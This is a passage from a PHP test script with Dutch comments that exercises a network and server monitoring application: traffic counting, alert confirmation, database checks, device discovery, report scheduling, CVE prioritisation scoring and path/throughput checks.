q('DELETE FROM checks WHERE id = ?', [$mgC]);
q('DELETE FROM hosts WHERE id = ?', [$mgH]);
save_setting('notify_quiet', $mgOld[0]);
save_setting('quiet_migrated', $mgOld[1] ?: '1');
save_setting('quiet_global', $mgOld[2]);
Quiet::reset();
// 1.188.0: andere bronnen: agent (netwerkkaart), SNMP (switchpoort met één MAC) en voorrang (UniFi > SNMP > agent)
q('DELETE FROM net_counters WHERE device_id IN (?, ?)', [$trA, $trB]);
q('DELETE FROM net_traffic WHERE device_id IN (?, ?)', [$trA, $trB]);
$t0 = time() - 2000;
$f1 = NetTraffic::feed($trB, 'agent', 1000, 500, $t0);                 // eerste stand
$f2 = NetTraffic::feed($trB, 'agent', 4000, 1500, $t0 + 300);          // +3000/+1000
$f3 = NetTraffic::feed($trB, 'unifi', 90000, 9000, $t0 + 400);         // UniFi neemt over: nog geen verschil
$f4 = NetTraffic::feed($trB, 'agent', 5000, 2000, $t0 + 500);          // UniFi is vers: agent telt niet
$f5 = NetTraffic::feed($trB, 'unifi', 91000, 9500, $t0 + 700);         // +1000/+500
$rate = (int) q('SELECT rate_rx FROM net_counters WHERE device_id = ?', [$trB])->fetchColumn();
q('INSERT INTO hosts (name, address, mode, enabled, agent_ips) VALUES (\'Agentserver\', \'10.186.0.1\', \'agent\', 1, \'\')');
$agHost = q('SELECT * FROM hosts WHERE id = ?', [(int) db()->lastInsertId()])->fetch();
NetTraffic::fromAgent($agHost, ['nic' => ['rx' => 100, 'tx' => 100]], $t0 + 100);
NetTraffic::fromAgent($agHost, ['nic' => ['rx' => 2100, 'tx' => 600]], $t0 + 400);
$agTr = q('SELECT SUM(rx) rx, SUM(tx) tx FROM net_traffic WHERE device_id = ?', [$trA])->fetch();
q('DELETE FROM hosts WHERE id = ?', [$agHost['id']]);
$ports = NetTraffic::snmpPorts(
    ['1.238.238.238.0.1.134' => '3', '1.170.187.204.0.0.1' => '5', '1.170.187.204.0.0.2' => '5'],   // poort 3: één MAC, poort 5: twee (uplink)
    [], ['3' => '103', '5' => '105'], ['103' => '7000', '105' => '1'], ['103' => '9000', '105' => '1']);
ok($f1 === null && $f2 === [3000, 1000] && $f3 === null && $f4 === null && $f5 === [1000, 500] && $rate === 3
    && (int) $agTr['rx'] === 2000 && (int) $agTr['tx'] === 500
    && $ports === ['ee:ee:ee:00:01:86' => [9000, 7000]],
    'bronnen: agent telt, UniFi neemt over zonder sprong en gaat voor, snelheid uit het verschil; agent via het adres van de server; SNMP alleen poorten met één MAC (in = upload)');
q('DELETE FROM net_wan_day');
q('DELETE FROM net_events WHERE device_id IN (?, ?)', [$trA, $trB]);
q('DELETE FROM net_devices WHERE id IN (?, ?)', [$trA, $trB]);
NetTraffic::purge();
// 1.185.0: status bevestigen: pas na N controles achter elkaar warning/critical, herstel apart, leeg = meteen
save_setting('confirm_fails', '');
save_setting('confirm_ok', '');
$cfBase = ['status' => STATUS_OK, 'last_checked' => now(), 'pend_status' => null, 'pend_count' => 0, 'confirm_fails' => null, 'confirm_ok' => null];
$cfOff = Monitor::confirmStatus($cfBase, STATUS_CRIT);
save_setting('confirm_fails', '3');
$cf1 = Monitor::confirmStatus($cfBase, STATUS_WARN);
$cf2 = Monitor::confirmStatus(['pend_status' => STATUS_WARN, 'pend_count' => 1] + $cfBase, STATUS_CRIT);   // warning en critical tellen samen
$cf3 = Monitor::confirmStatus(['pend_status' => STATUS_CRIT, 'pend_count' => 2] + $cfBase, STATUS_CRIT);
$cfReset = Monitor::confirmStatus(['pend_status' => STATUS_CRIT, 'pend_count' => 2] + $cfBase, STATUS_OK);   // tussendoor goed: telling weg
$cfNew = Monitor::confirmStatus(['last_checked' => null] + $cfBase, STATUS_CRIT);   // nieuwe check: meteen
$cfOwn = Monitor::confirmStatus(['confirm_fails' => 1] + $cfBase, STATUS_CRIT);   // eigen 1 = meteen, ook al staat algemeen 3
$cfRecNow = Monitor::confirmStatus(['status' => STATUS_CRIT] + $cfBase, STATUS_OK);
save_setting('confirm_ok', '2');
$cfRec1 = Monitor::confirmStatus(['status' => STATUS_CRIT] + $cfBase, STATUS_OK);
$cfRec2 = Monitor::confirmStatus(['status' => STATUS_CRIT, 'pend_status' => STATUS_OK, 'pend_count' => 1] + $cfBase, STATUS_OK);
// 1.191.2: nog nooit echt gemeten (alleen onbekend): de eerste echte meting geldt meteen; wel ooit gemeten: gewoon bevestigen
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-cf-onb', '192.0.2.77', 'remote')");
$cfH = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, target, name, status) VALUES (?, 'ping', '192.0.2.77', 'onb', 3)", [$cfH]);
$cfC = (int) db()->lastInsertId();
q('INSERT INTO results (check_id, status, value) VALUES (?, 3, NULL)', [$cfC]);
$cfFirst = Monitor::confirmStatus(['id' => $cfC, 'status' => STATUS_UNKNOWN] + $cfBase, STATUS_OK);
q('INSERT INTO results (check_id, status, value) VALUES (?, 0, 1)', [$cfC]);
$cfAgain = Monitor::confirmStatus(['id' => $cfC, 'status' => STATUS_UNKNOWN] + $cfBase, STATUS_OK);
q('DELETE FROM hosts WHERE id = ?', [$cfH]);
save_setting('confirm_fails', '');
save_setting('confirm_ok', '');
ok($cfOff === [STATUS_CRIT, null, 0] && $cf1 === [STATUS_OK, STATUS_WARN, 1] && $cf2 === [STATUS_OK, STATUS_CRIT, 2] && $cf3 === [STATUS_CRIT, null, 0]
    && $cfReset === [STATUS_OK, null, 0] && $cfNew === [STATUS_CRIT, null, 0] && $cfOwn === [STATUS_CRIT, null, 0]
    && $cfRecNow === [STATUS_OK, null, 0] && $cfRec1 === [STATUS_CRIT, STATUS_OK, 1] && $cfRec2 === [STATUS_OK, null, 0]
    && $cfFirst === [STATUS_OK, null, 0] && $cfAgain === [STATUS_UNKNOWN, STATUS_OK, 1],
    'status bevestigen: leeg = meteen, na 3 mislukte (warning en critical samen) critical, tussendoor goed = opnieuw, nieuwe check meteen, eigen waarde gaat voor, herstel na 2, eerste echte meting na alleen onbekend meteen');
// 1.193.0: bevestigen per soort check (check → soort → algemeen), en waar staat de check (van meting tot melding)
save_setting('confirm_fails', '3');
save_setting('confirm_types', json_encode(['disk' => ['f' => '1', 'o' => ''], 'xx bad' => ['f' => '5']]));
$ctDisk = Monitor::confirmNeeded(['type' => 'disk'], false);
$ctPing = Monitor::confirmNeeded(['type' => 'ping'], false);
$ctOwn = Monitor::confirmNeeded(['type' => 'disk', 'confirm_fails' => 4], false);
$ctBad = array_key_exists('xx bad', Monitor::confirmTypes());
save_setting('notify_fails', '1');
save_setting('confirm_fast', '1');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-flow', '192.0.2.93', 'remote')");
$flH = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, target, name, interval_sec, status, pend_status, pend_count, status_since, last_checked) VALUES (?, 'ping', '192.0.2.93', 'flow', 60, 0, 2, 1, NOW(), NOW())", [$flH]);
$flC = q('SELECT * FROM checks WHERE id = ?', [(int) db()->lastInsertId()])->fetch();
q('INSERT INTO results (check_id, status, value) VALUES (?, 2, NULL)', [$flC['id']]);
$fl = Monitor::flow($flC);
q('DELETE FROM hosts WHERE id = ?', [$flH]);
save_setting('confirm_fails', '');
save_setting('confirm_types', '');
ok($ctDisk === 1 && $ctPing === 3 && $ctOwn === 4 && !$ctBad && $fl['raw'] === 2 && $fl['pend'] === 2 && $fl['need'] === 3 && $fl['pend_n'] === 1
    && ($fl['eta'] ?? -1) >= 99 && ($fl['eta'] ?? 0) <= 101,
    'status bevestigen per soort: disk 1, ping de algemene 3, eigen waarde gaat voor, ongeldige soort weg; popup: ruwe meting critical, bevestigen 1/3, melding over ±100 s (40 s sneller bevestigen + meldregel na 1 min)');

// 1.200.0: databasecheck via de agent: een meting per verbinding, overzicht en losse waarden, MariaDB en PostgreSQL
q("INSERT INTO hosts (name, address, mode, agent_seen, enabled) VALUES ('ci-db', '10.0.0.9', 'agent', NOW(), 1)");
$dbh = q("SELECT * FROM hosts WHERE name = 'ci-db'")->fetch();
$dbCheck = static function (?string $metric, array $o, ?float $w = null, ?float $c = null) use ($dbh): array {
    q('INSERT INTO checks (host_id, type, metric, name, target, options, warn_threshold, crit_threshold, interval_sec, enabled) VALUES (?, ?, ?, ?, ?, ?, ?, ?, 60, 1)',
        [$dbh['id'], 'mysql', $metric, 'db ' . ($metric ?? 'overzicht'), '', json_encode(['via' => 'agent'] + $o), $w, $c]);
    return q('SELECT * FROM checks WHERE id = ?', [(int) db()->lastInsertId()])->fetch();
};
$myO = $dbCheck(null, ['engine' => 'mysql', 'longq' => 60], 500, 2000);
$myR = $dbCheck('repl', ['engine' => 'mysql'], 60, 300);
$pgO = $dbCheck(null, ['engine' => 'pgsql'], 500, 2000);
$pgW = $dbCheck('wrap', ['engine' => 'pgsql'], 50, 75);
$myKv = ['Uptime' => '5000', 'Threads_connected' => '10', 'Threads_running' => '2', 'Questions' => '1000', 'v:max_connections' => '100', 'v:version' => '10.11.6-MariaDB',
    'repl:Slave_IO_Running' => 'No', 'repl:Slave_SQL_Running' => 'Yes', 'repl:Last_IO_Error' => 'error connecting to master', 'longq:1' => '120|app|shop|' . base64_encode('SELECT * FROM orders'),
    'size:shop' => '2000000000', 'wsrep_cluster_status' => 'Disconnected', 'wsrep_cluster_size' => '0'];
$pgKv = ['version' => '16.4', 'uptime' => '900', 'conn' => '5', 'max_conn' => '100', 'active' => '1', 'xact' => '10', 'blks_hit' => '990', 'blks_read' => '10',
    'wrap_age' => (string) (int) (0.6 * 2147483648), 'idle_tx' => '0', 'recovery' => '0', 'replicas' => '0', 'size:app' => '500000'];
Db::fromAgent($dbh, ['db' => [Db::key(Db::opts($myO)) => ['ok' => 1, 'ms' => 12, 'kv' => $myKv, 'at' => time()],
    Db::key(Db::opts($pgO)) => ['ok' => 1, 'ms' => 30, 'kv' => $pgKv, 'at' => time()]]], now());
$r1 = Checks::run($myO, $dbh);
$r2 = Checks::run($myR, $dbh);
$r3 = Checks::run($pgO, $dbh);
$r4 = Checks::run($pgW, $dbh);
ok($r1['status'] === STATUS_CRIT && str_contains($r1['message'], 'Replicatie staat stil') && str_contains($r1['message'], 'Query loopt al') && !str_contains($r1['message'], 'Galera')
    && $r2['status'] === STATUS_CRIT && $r3['status'] === STATUS_WARN && str_contains($r3['message'], 'wraparound') && $r4['status'] === STATUS_WARN && abs((float) $r4['value'] - 60.0) < 0.1,
    'Databasecheck: replicatie stil = CRITICAL, lange query, geen Galera zonder cluster, wraparound 60% = WARNING (overzicht en losse waarde)');
$lines = Db::agentLines((int) $dbh['id'], false);
ok(count($lines) === 4 && count(array_unique(array_map(static fn($l) => explode("\t", $l)[8], $lines))) === 2 && !str_contains(implode("\n", $lines), base64_encode('x')),
    'Databasecheck: één verbinding per database voor de agent (checks delen de meting), wachtwoord alleen versleuteld');
$st = Db::state($myO);
ok(isset($st['prev']['c_queries'], $st['m']['m']['repl']) && (new ReflectionMethod('CheckInfo', 'detail'))->invoke(null, $myO)['kind'] === 'db',
    'Databasecheck: tussenstand voor de volgende keer en het beeld voor de popup');

// 1.197.0: netwerk in het kort voor de Home Assistant-kaart (GET /v1.php/network), met en zonder IDS
$nw = Mds::network(false);
$nwi = Mds::network(true);
ok(in_array($nw['status'], [0, 1, 2], true) && is_array($nw['problems']) && is_array($nw['paths']) && $nw['ids'] === null && is_array($nwi['ids'])
    && array_key_exists('internet', $nw) && array_key_exists('month', $nw) && array_key_exists('devices', $nw),
    'HA-netwerkkaart: oordeel met redenen, internet, maand, apparaten en paden; IDS alleen met het recht IDS lezen');
ok(is_file(__DIR__ . '/../../public/assets/rzmon-network-card.js') && str_contains((string) file_get_contents(__DIR__ . '/../../public/assets/rzmon-network-card.js'), "customElements.define('rzmon-network-card'"),
    'HA-netwerkkaart: het kaartbestand bestaat en definieert rzmon-network-card');
// 1.198.0: met servers erbij (?servers=1): per server status, CPU/RAM/disk en problemen; zonder: geen servers
$nws = Mds::network(false, [['id' => 1, 'name' => 'srv', 'enabled' => true, 'mode' => 'agent', 'status' => 2, 'in_maintenance' => false, 'agent_seen' => date('c'),
    'checks' => [['type' => 'cpu', 'name' => 'CPU', 'enabled' => true, 'info' => false, 'in_maintenance' => false, 'status' => 2, 'value' => 97.0]]]]);
ok($nw['servers'] === null && is_array($nws['servers']) && $nws['servers'][0]['cpu'] === 97.0 && $nws['servers'][0]['problems'] === 1 && $nws['status'] === 2
    && in_array('srv · CPU', array_column($nws['problems'], 'text'), true),
    'HA-netwerkkaart: servers met CPU/RAM/disk en problemen, en ze tellen mee in het oordeel');

// 1.194.0: mDS (Mobile device summary): beveiliging en netwerk in één keer, ook als een module uit staat
$mds = Mds::data();
ok(is_array($mds['sec']) && isset($mds['sec']['inc'], $mds['sec']['blk_today'], $mds['sec']['logins']) && array_key_exists('vulns', $mds['sec'])
    && is_array($mds['net']) && array_key_exists('wan', $mds['net']) && is_array($mds['net']['top']),
    'mDS: beveiliging (incidenten, blokkades, logins, kwetsbaarheden, datalekken) en netwerk (internet, maand, nieuwe apparaten, top 3) zonder fouten');

// 1.183.0: Netwerk → Ontdekken: poorten, domeinen (eerst leren), aanwezigheid, voorstellen en met één klik in RzSense
q("DELETE FROM net_devices WHERE mac = 'ee:ee:ee:00:01:83'");
q("INSERT INTO net_devices (mac, ip, random_mac, vendor, kind, status, ports, info, first_seen, last_seen) VALUES ('ee:ee:ee:00:01:83', '10.183.0.9', 0, 'Reolink', 'camera', 'new', '[80,554]', '{}', NOW(), NOW())");
$ndId = (int) db()->lastInsertId();
NetDiscover::ports($ndId, null, [80, 554]);
NetDiscover::ports($ndId, [80, 554], [23, 80]);
$ndInfo = [];
NetDiscover::domains($ndId, $ndInfo, ['a.reolink.com' => 5], time() - 10 * 86400);
NetDiscover::domains($ndId, $ndInfo, ['api.reolink.com' => 3, 'x.tuyacn.com' => 9, 'cam.local' => 1]);
NetDiscover::presence([$ndId], strtotime('today 03:30'));
NetDiscover::presence([$ndId], strtotime('today 05:10'));
$ndEv = array_values(array_filter(NetDiscover::events(1), fn($e) => $e['device'] === $ndId));
$ndKinds = array_column($ndEv, 'kind');
$ndPres = NetDiscover::presenceGrid(1)[$ndId][date('Y-m-d')] ?? 0;
$ndDev = array_values(array_filter(NetScan::list(), fn($d) => (int) $d['id'] === $ndId))[0];
$ndSug = NetDiscover::suggest($ndDev);
$ndHost = NetDiscover::adopt($ndId, ['ping', 'p23x', 'p80'], 'Testcamera', 'test');
$ndChecks = q('SELECT type, target FROM checks WHERE host_id = ? ORDER BY id', [$ndHost])->fetchAll();
ok(in_array('ports_new', $ndKinds, true) && in_array('ports_gone', $ndKinds, true) && in_array('domains', $ndKinds, true) && count($ndEv) === 3
    && $ndEv[0]['kind'] === 'domains' && $ndEv[0]['detail']['domains'] === ['tuyacn.com'] && NetDiscover::baseDomain('a.b.voorbeeld.co.uk') === 'voorbeeld.co.uk'
    && $ndPres === ((1 << 3) | (1 << 5)) && array_column($ndSug, 'key') === ['ping', 'p80', 'p554']
    && count($ndChecks) === 2 && $ndChecks[1]['target'] === 'http://10.183.0.9/' && q('SELECT kind FROM hosts WHERE id = ?', [$ndHost])->fetchColumn() === 'camera'
    && q('SELECT status FROM net_devices WHERE id = ?', [$ndId])->fetchColumn() === 'known',
    'ontdekken: nieuwe en gesloten poort, nieuw domein pas na het leren (lokaal genegeerd), uren gezien, voorstel per poort, met één klik in RzSense');
q('DELETE FROM checks WHERE host_id = ?', [$ndHost]);
q('DELETE FROM hosts WHERE id = ?', [$ndHost]);
q('DELETE FROM net_events WHERE device_id = ?', [$ndId]);
q('DELETE FROM net_presence WHERE device_id = ?', [$ndId]);
q('DELETE FROM net_devices WHERE id = ?', [$ndId]);
// 1.182.0: functietabel: status uit de instellingen, elke rij compleet, FEATURES.md loopt niet achter
$ftSt = [Features::status('', []), Features::status('x_on', ['x_on' => '1']), Features::status('x_on', ['x_on' => '0']), Features::status('x_on|x_key', ['x_on' => '1', 'x_key' => '']), Features::status('backup_freq', ['backup_freq' => 'off'])];
$ftRows = Features::rows();
$ftOk = count($ftRows) === count(Features::LIST);
foreach (Features::LIST as $r) $ftOk = $ftOk && isset(Features::GROUPS[$r[0]]) && count($r[1]) === 2 && count($r[2]) === 2 && preg_match('/^\d+\.\d+\.\d+$/', $r[3]);
exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg(__DIR__ . '/../../tools/features-table.php') . ' --check 2>&1', $ftOut, $ftRc);
ok($ftSt === ['always', 'on', 'off', 'unset', 'off'] && $ftOk && $ftRc === 0, 'functietabel: altijd/aan/uit/niet ingesteld, elke rij heeft een groep, NL+EN en een versie, FEATURES.md is bijgewerkt');
// 1.180.0: Rapporten: de oude instellingen worden overgenomen, wanneer een rapport aan de beurt is, één keer per periode, de inhoud
save_setting('reports', '');
save_setting('ids_weekly', 'both');
save_setting('ids_weekly_day', '3');
save_setting('ids_weekly_time', '07:30');
save_setting('report_monthly', '1');
$rpCfg = Reports::cfg();
$rpWed = strtotime('2026-11-04 08:00');   // een woensdag
$rpSaved = Reports::save(['vulns' => ['on' => 1, 'freq' => 'week', 'day' => 9, 'time' => '25:00', 'email' => 1], 'all' => ['on' => 1, 'day' => 40, 'parts' => ['vulns', 'onzin']]]);
$rpDoc = Reports::build('vulns');
$rpAll = Reports::build('all');
ok($rpCfg['ids_week']['on'] && $rpCfg['ids_week']['day'] === 3 && $rpCfg['ids_week']['time'] === '07:30' && $rpCfg['ids_week']['email'] && $rpCfg['ids_week']['push'] && $rpCfg['month']['on']
    && Reports::due('ids_week', $rpCfg['ids_week'], $rpWed) === '2026-W45' && Reports::due('ids_week', $rpCfg['ids_week'], strtotime('2026-11-04 07:00')) === null
    && Reports::due('ids_week', $rpCfg['ids_week'], strtotime('2026-11-05 08:00')) === null
    && Reports::due('month', ['on' => true, 'freq' => 'month', 'day' => 1, 'time' => '07:00'], $rpWed) === '2026-11'
    && $rpSaved['vulns']['day'] === 7 && $rpSaved['vulns']['time'] === '08:00' && $rpSaved['all']['day'] === 28 && $rpSaved['all']['parts'] === ['vulns']
    && setting('ids_weekly') === 'both' && str_contains($rpDoc['html'], '<!doctype html>') && $rpDoc['text'] !== '' && str_contains($rpAll['html'], '<section>'),
    'rapporten: oude instellingen overgenomen, aan de beurt op de dag na de tijd (één keer per week/maand), grenzen bewaakt, HTML en tekst');
save_setting('reports', '');
// 1.179.0: rugbaarheid: score uit de bronnen, SSVC lezen, map in Vulnrichment, oordeel van de AI, alleen veilige Mastodon-adressen
q("INSERT IGNORE INTO vuln_cve (cve, severity, kev, epss) VALUES ('CVE-2099-7001', 4, 1, 0.81)");
$bz = CveBuzz::update('CVE-2099-7001', ['gh' => 31, 'hn' => 40, 'hn7' => 12, 'md7' => 25, 'edb' => true, 'nuclei' => true, 'ssvc' => ['e' => 'active', 'a' => 'yes', 't' => 'total']]);
$bzQuiet = CveBuzz::score(['gh' => 0, 'hn' => 0, 'hn7' => 0, 'md7' => 0], null);
$bzSsvc = CveBuzz::ssvc(['containers' => ['adp' => [['metrics' => [['other' => ['type' => 'ssvc', 'content' => ['options' => [['Exploitation' => 'poc'], ['Automatable' => 'no'], ['Technical Impact' => 'total']]]]]]]]]]);
$bzInfo = CveBuzz::info('CVE-2099-7001');
ok($bz['score'] === 100 && $bz['exploit'] === 60 && $bz['talk'] >= 30 && $bzQuiet === [0, 0, 0] && $bzSsvc === ['e' => 'poc', 'a' => 'no', 't' => 'total']
    && CveBuzz::bucket('3094') === '3xxx' && CveBuzz::bucket('12345') === '12xxx' && CveBuzz::bucket('123') === '0xxx'
    && CveBuzz::verdict("OORDEEL: **eerst doen**\n### Waarom") === 'now' && CveBuzz::verdict('VERDICT: can wait') === 'later' && CveBuzz::verdict('geen oordeel') === ''
    && CveBuzz::safeUrl('https://infosec.exchange') && !CveBuzz::safeUrl('http://infosec.exchange') && !CveBuzz::safeUrl('https://10.0.0.1') && !CveBuzz::safeUrl('https://a.b:8443')
    && CveBuzz::trend([[date('Y-m-d', time() - 9 * 86400), 40], [date('Y-m-d'), 70]], 70) === 30 && $bzInfo['score'] === 100 && $bzInfo['id'] > 0
    && CveBuzz::info('geen-cve') === null && str_contains(CveBuzz::why($bz['data']), 'actief misbruikt'),
    'rugbaarheid: alles = 100 (exploits 60), stil = 0, SSVC en map voor CISA, AI-oordeel, Mastodon alleen via https naar een naam, stijging in 7 dagen');
q("DELETE FROM vuln_buzz WHERE cve = 'CVE-2099-7001'");
q("DELETE FROM vuln_cve WHERE cve = 'CVE-2099-7001'");
// 1.178.0: algemene SNMP-instelling (een server volgt hem of heeft eigen instellingen) en 🧪 Test (RzSense-deel + zelftest van de agent)
save_setting(SnmpMonitor::GLOBAL_KEY, '');
$sgNo = SnmpMonitor::clean(['on' => 1, 'use' => 'global'], null);
save_setting(SnmpMonitor::GLOBAL_KEY, json_encode(['v' => '3', 'port' => 161, 'user' => 'rzmon', 'level' => 'authPriv', 'auth_proto' => 'SHA256', 'auth_pass' => 'geheimgeheim', 'priv_proto' => 'AES', 'priv_pass' => 'geheimgeheim2']));
$sgYes = SnmpMonitor::clean(['on' => 1, 'use' => 'global'], null);
$sgCfg = SnmpMonitor::config(SnmpMonitor::USE_GLOBAL);
$sgMask = SnmpMonitor::masked(SnmpMonitor::USE_GLOBAL);
$sgOwn = SnmpMonitor::config(json_encode(['v' => '2c', 'port' => 161, 'community' => 'thuis']));
q("INSERT INTO hosts (name, address, mode, agent_seen, agent_version, agent_tick) VALUES ('ci-zelftest', '192.0.2.71', 'agent', NOW(), '1.79.0', 30)");
$atH = (int) db()->lastInsertId();
$atId = AgentTest::start($atH);
$atLines = AgentTest::agentLines($atH);
$atWait = AgentTest::result($atH, $atId);
AgentTest::fromAgent(['id' => $atH], ['selftest' => ['id' => $atId, 'now' => time() - 200, 'items' => [['k' => 'url', 'ok' => 'ok', 'd' => 'bereikbaar'], ['k' => 'BAD key', 'ok' => 'ok', 'd' => 'x'], ['k' => 'disk', 'ok' => 'raar', 'd' => 'y']]]]);
$atDone = AgentTest::result($atH, $atId);
$atSkew = array_values(array_filter($atDone['agent'] ?? [], fn($i) => $i['k'] === 'skew'))[0] ?? null;
ok(is_string($sgNo) && $sgYes === ['use' => 'global'] && ($sgCfg['user'] ?? '') === 'rzmon' && ($sgMask['use'] ?? '') === 'global' && ($sgMask['auth_pass'] ?? '') === '••••••••'
    && ($sgOwn['community'] ?? '') === 'thuis'
    && $atLines === ["0\tselftest\t$atId"] && $atWait['pending'] === true && $atWait['agent'] === null && $atWait['can'] === true
    && count($atDone['agent']) === 3 && $atDone['agent'][1]['ok'] === 'skip' && ($atSkew['ok'] ?? '') === 'bad' && AgentTest::agentLines($atH) === []
    && in_array('contact', array_column($atDone['server'], 'k'), true),
    'SNMP: zonder algemene instelling geweigerd, daarna volgt de server hem (gemaskeerd naar de browser); 🧪 Test: regel voor de agent, wachten, antwoord met klokverschil, vreemde sleutels eruit');
q('DELETE FROM hosts WHERE id = ?', [$atH]);
save_setting(SnmpMonitor::GLOBAL_KEY, '');
// 1.177.0: pad-check: regels voor de agent, metingen opslaan, beoordelen (doel, tussenliggend apparaat, linksnelheid via UniFi, doorvoer)
q("INSERT INTO hosts (name, address, mode, agent_seen, agent_version) VALUES ('ci-pad-doel', '192.0.2.61', 'agent', NOW(), '1.78.0')");
$pdH = (int) db()->lastInsertId();
$tnSt->execute([$pdH, 'caps', json_encode(['iperf3', 'mtr']), now()]);
q("INSERT INTO checks (host_id, type, target, name, interval_sec, warn_threshold, crit_threshold, options) VALUES (?, 'path', '1.1.1.1', 'pad', 300, 50, 150, ?)",
    [$tnH, json_encode(['via' => ['192.0.2.5'], 'tp' => 1, 'tp_every' => 3600, 'tp_min' => 200])]);
$pcId = (int) db()->lastInsertId();
$pcLines = Paths::agentLines($tnH);
$pdLines = Paths::agentLines($pdH);
$pcReq = json_decode((string) q("SELECT value FROM agent_data WHERE host_id = ? AND metric = ?", [$tnH, 'pathreq:' . $pcId])->fetchColumn(), true);
save_setting('path_unifi_cache', json_encode(['at' => time() + 3600, 'd' => ['error' => null,
    'switches' => ['aa:00:00:00:00:01' => ['mac' => 'aa:00:00:00:00:01', 'name' => 'USW', 'ip' => '192.0.2.10', 'model' => '', 'type' => 'usw',
        'ports' => [5 => ['idx' => 5, 'name' => 'Port 5', 'up' => true, 'speed' => 1000, 'full' => true, 'uplink' => false, 'rx_err' => 0, 'tx_err' => 0],
            8 => ['idx' => 8, 'name' => 'Port 8', 'up' => true, 'speed' => 100, 'full' => true, 'uplink' => true, 'rx_err' => 3, 'tx_err' => 0]],
        'uplink' => ['mac' => null, 'port' => 0, 'local' => 8, 'speed' => 100, 'type' => 'wire']]],
    'clients' => ['192.0.2.60' => ['mac' => null, 'sw' => 'aa:00:00:00:00:01', 'port' => 5, 'name' => 'ci']]]]));
$tnSt->execute([$tnH, 'pathmax:' . $pcId, json_encode(['nic' => 1000, 'port' => 1000, 'uplink' => 1000]), now()]);
$pcHost = q('SELECT * FROM hosts WHERE id = ?', [$tnH])->fetch();
$pcRun = static function (array $via, array $ping, ?array $tp = null) use ($pcHost, $pcId) {
    Paths::fromAgent($pcHost, ['path' => [$pcId => ['at' => time(), 'tool' => 'mtr', 'dst' => '1.1.1.1', 'dev' => 'eth0', 'src' => '192.0.2.60', 'gw' => '192.0.2.1', 'speed' => 1000, 'virt' => '',
        'hops' => [['n' => 1, 'ip' => '192.0.2.1', 'loss' => 0, 'avg' => 1.2], ['n' => 2, 'ip' => '203.0.113.9', 'loss' => 60, 'avg' => 9.1], ['n' => 3, 'ip' => '1.1.1.1', 'loss' => 0, 'avg' => 12.0]],
        'via' => [$via], 'ping' => $ping] + ($tp ? ['tp' => $tp] : [])]]);
    return Paths::check(q('SELECT * FROM checks WHERE id = ?', [$pcId])->fetch(), $pcHost);
};
$pr1 = $pcRun(['ip' => '192.0.2.5', 'loss' => 0, 'avg' => 0.5], ['ip' => '1.1.1.1', 'loss' => 0, 'avg' => 12.0], ['to' => '192.0.2.61', 'mbit' => 94.0, 'key' => $pcReq['key'] ?? '']);
$pr2 = $pcRun(['ip' => '192.0.2.5', 'loss' => 100, 'avg' => null], ['ip' => '1.1.1.1', 'loss' => 0, 'avg' => 12.0]);
$pr3 = $pcRun(['ip' => '192.0.2.5', 'loss' => 0, 'avg' => 0.5], ['ip' => '1.1.1.1', 'loss' => 100, 'avg' => null]);
ok(in_array("$pcId\tpath\t1.1.1.1\t192.0.2.5\t300", $pcLines, true) && ($pcReq['host'] ?? 0) === $pdH && (bool) preg_grep('/^0\tiperfs\t5201\t\d+$/', $pdLines)
    && $pr1['status'] === STATUS_WARN && str_contains($pr1['message'], 'uplink') && str_contains($pr1['message'], '94') && $pr1['value'] === 12.0
    && !str_contains($pr1['message'], '203.0.113.9') && $pr2['status'] === STATUS_CRIT && $pr3['status'] === STATUS_CRIT && str_contains($pr3['message'], 'onbereikbaar')
    && str_starts_with((string) json_decode((string) $pr1['path_sum'], true)['d'], 'g'),
    'pad-check: opdracht voor de agent, doorvoertest naar een server met iperf3, uplink op 100 Mbit en lage doorvoer = WARNING, verlies bij een tussenhop van de provider telt niet, switch of doel weg = CRITICAL');
// 1.189.2: een volgend rapport zonder nieuwe meting ruimt de meting niet op (anders bleef de check op onbekend)
$tnSt->execute([$tnH, 'ci_oud', '1', date('Y-m-d H:i:s', time() - 120)]);
q("UPDATE agent_data SET updated_at = NOW() - INTERVAL 2 MINUTE WHERE host_id = ? AND metric LIKE 'path%'", [$tnH]);
$tnSt->execute([$tnH, 'path:999999', '{}', date('Y-m-d H:i:s', time() - 120)]);
Paths::cleanAgentData($tnH, now());
$pr4 = Paths::check(q('SELECT * FROM checks WHERE id = ?', [$pcId])->fetch(), $pcHost);
$left = q('SELECT metric FROM agent_data WHERE host_id = ?', [$tnH])->fetchAll(PDO::FETCH_COLUMN);
ok($pr4['status'] === STATUS_CRIT && in_array('path:' . $pcId, $left, true) && in_array('pathmax:' . $pcId, $left, true) && !in_array('ci_oud', $left, true) && !in_array('path:999999', $left, true),
    'pad-check na een rapport zonder nieuwe meting: de meting blijft (niet onbekend), oude regels en die van verwijderde checks gaan weg');
// 1.191.1: een nieuwe meting wordt meteen beoordeld (niet pas na het interval), maar niet twee keer in hetzelfde rapport
q('UPDATE checks SET status = 3, last_checked = NOW() - INTERVAL 1 MINUTE WHERE id = ?', [$pcId]);
$pfSince = now();
$pcRun(['ip' => '192.0.2.5', 'loss' => 0, 'avg' => 0.5], ['ip' => '1.1.1.1', 'loss' => 0, 'avg' => 12.0]);
Paths::runFresh($pfSince);
$pf1 = q('SELECT status, (SELECT COUNT(*) FROM results WHERE check_id = c.id) AS n FROM checks c WHERE id = ?', [$pcId])->fetch();
$pcRun(['ip' => '192.0.2.5', 'loss' => 0, 'avg' => 0.5], ['ip' => '1.1.1.1', 'loss' => 0, 'avg' => 12.0]);
Paths::runFresh($pfSince);
$pf2 = (int) q('SELECT COUNT(*) FROM results WHERE check_id = ?', [$pcId])->fetchColumn();
ok((int) $pf1['status'] !== 3 && $pf2 === (int) $pf1['n'], 'pad-check: een nieuwe meting wordt meteen beoordeeld (niet meer onbekend), maar niet twee keer in hetzelfde rapport');
// 1.192.0: doorvoertest aan en geen iperf3: de agent installeert het (één opdracht, niet opnieuw); zonder commando's als root niet
q("INSERT INTO hosts (name, address, mode, agent_seen, agent_version, commands) VALUES ('ci-ip-zender', '192.0.2.81', 'agent', NOW(), '1.80.0', 'root')");
$ipA = (int) db()->lastInsertId();
q("INSERT INTO hosts (name, address, mode, agent_seen, agent_version, commands) VALUES ('ci-ip-noroot', '192.0.2.82', 'agent', NOW(), '1.80.0', 'off')");
